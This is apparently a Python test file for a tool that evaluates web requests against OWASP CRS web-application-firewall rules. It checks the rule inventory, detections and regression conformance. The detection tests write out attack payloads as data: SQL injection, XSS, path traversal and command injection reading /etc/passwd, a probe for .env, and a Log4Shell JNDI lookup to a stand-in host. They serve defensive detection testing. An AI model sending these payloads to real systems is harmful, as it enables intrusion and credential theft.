"""The OWASP CRS evaluator: the rules load as published, and CRS's own tests behave as recorded."""

import json
import unittest
from pathlib import Path

from watchpost import crs, crs_seclang

DATA = Path(__file__).resolve().parent / "data"
BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0"


def request(url, agent=BROWSER, method="GET"):
    return {"url": url, "method": method, "http_version": "HTTP/1.1", "user_agent": agent}


def matched(url, **kwargs):
    paranoia = kwargs.pop("paranoia", 1)
    return {m.id for m in crs.evaluate(request(url, **kwargs), paranoia)}


class LoadTests(unittest.TestCase):
    def test_inventory_of_the_pinned_release(self):
        engine = crs.engine()
        detections = [r for r in engine.rules if r.detects]
        self.assertEqual(engine.version, "4.32.0")
        self.assertEqual((len(engine.rules), len(detections)), (641, 349))
        self.assertEqual(sum(len(r.links) - 1 for r in engine.rules), 78)
        by_status = {s: sum(r.status == s for r in detections) for s in ("full", "url-only", "unsupported")}
        self.assertEqual(by_status, {"full": 30, "url-only": 196, "unsupported": 123})

    def test_every_unsupported_rule_says_why(self):
        for rule in crs.engine().rules:
            if rule.status == "unsupported":
                self.assertTrue(rule.reason, rule.id)

    def test_an_unknown_operator_is_refused(self):
        with self.assertRaises(crs_seclang.CrsError):
            crs_seclang._link("ARGS", "@somethingNew x", [])


class EvaluateTests(unittest.TestCase):
    def test_attacks_keep_their_crs_ids(self):
        for url, rule in (("/p?id=1%27%20UNION%20SELECT%20password%20FROM%20users--%20-", 942190),
                          ("/s?q=%3Cscript%3Ealert(1)%3C/script%3E", 941110),
                          ("/f?file=../../../../etc/passwd", 930120),
                          ("/x?a=${jndi:ldap://evil.example/a}", 944150),
                          ("/r?c=;cat%20/etc/passwd", 932160),
                          ("/.env", 930130)):
            with self.subTest(url=url):
                self.assertIn(rule, matched(url))

    def test_scanner_user_agent(self):
        found = crs.evaluate(request("/item1919", "Fuzz Faster U Fool v2.1.0-dev"))
        self.assertEqual([(m.id, m.category, m.score, m.field) for m in found],
                         [(913100, "scanner", 5, "REQUEST_HEADERS:User-Agent")])

    def test_ordinary_requests_match_nothing(self):
        for url in ("/", "/item1919", "/api/items?id=42&sort=name",
                    "/search?q=how+to+select+a+union+representative"):
            with self.subTest(url=url):
                self.assertEqual(matched(url), set())

    def test_paranoia_level_and_disabled_rules(self):
        url = "/p?id=1%27%20UNION%20SELECT%20password%20FROM%20users--%20-"
        self.assertLess(matched(url), matched(url, paranoia=4))
        self.assertNotIn(942190, {m.id for m in crs.evaluate(request(url), 1, frozenset({942190}))})

    def test_zero_padded_entities_are_still_decoded(self):
        padded = "&#x24;&#" + "0" * 60 + "123;jndi:ldap://evil.example/a}"
        self.assertIn(944150, matched("/", agent=padded))

    def test_the_event_is_not_changed(self):
        event = request("/p?id=%27+or+1=1--")
        before = dict(event)
        crs.evaluate(event)
        self.assertEqual(event, before)

    def test_an_event_without_a_url_matches_nothing(self):
        self.assertEqual(crs.evaluate({"message": "login failed"}), [])


class ConformanceTests(unittest.TestCase):
    """CRS's regression cases, as far as an access log carries them (scripts/build_crs_tests.py).

    tests/data/crs_baseline.json lists the cases that do not behave as CRS expects, with the reason. A change
    in either direction fails here, so a fix or a regression is seen and the list is updated on purpose.
    """

    def test_cases_behave_as_recorded(self):
        cases = json.loads((DATA / "crs_regression.json").read_text(encoding="utf-8"))
        baseline = json.loads((DATA / "crs_baseline.json").read_text(encoding="utf-8"))
        engine = crs.engine()
        wrong = {c["id"] for c in cases
                 if (c["rule"] in {m.id for m in engine.evaluate(c, 4)}) != c["match"]}
        recorded = {case for ids in baseline.values() for case in ids}
        self.assertEqual(sorted(wrong - recorded), [], "newly wrong")
        self.assertEqual(sorted(recorded - wrong), [], "now right: remove from the baseline")

    def test_no_case_that_only_uses_the_url_is_missed_by_a_full_rule(self):
        cases = json.loads((DATA / "crs_regression.json").read_text(encoding="utf-8"))
        engine = crs.engine()
        full = {r.id for r in engine.rules if r.status == "full"}
        for case in cases:
            if case["rule"] in full and not case.get("body") and not case.get("cookie"):
                with self.subTest(case=case["id"]):
                    self.assertEqual(case["rule"] in {m.id for m in engine.evaluate(case, 4)}, case["match"])


if __name__ == "__main__":
    unittest.main()
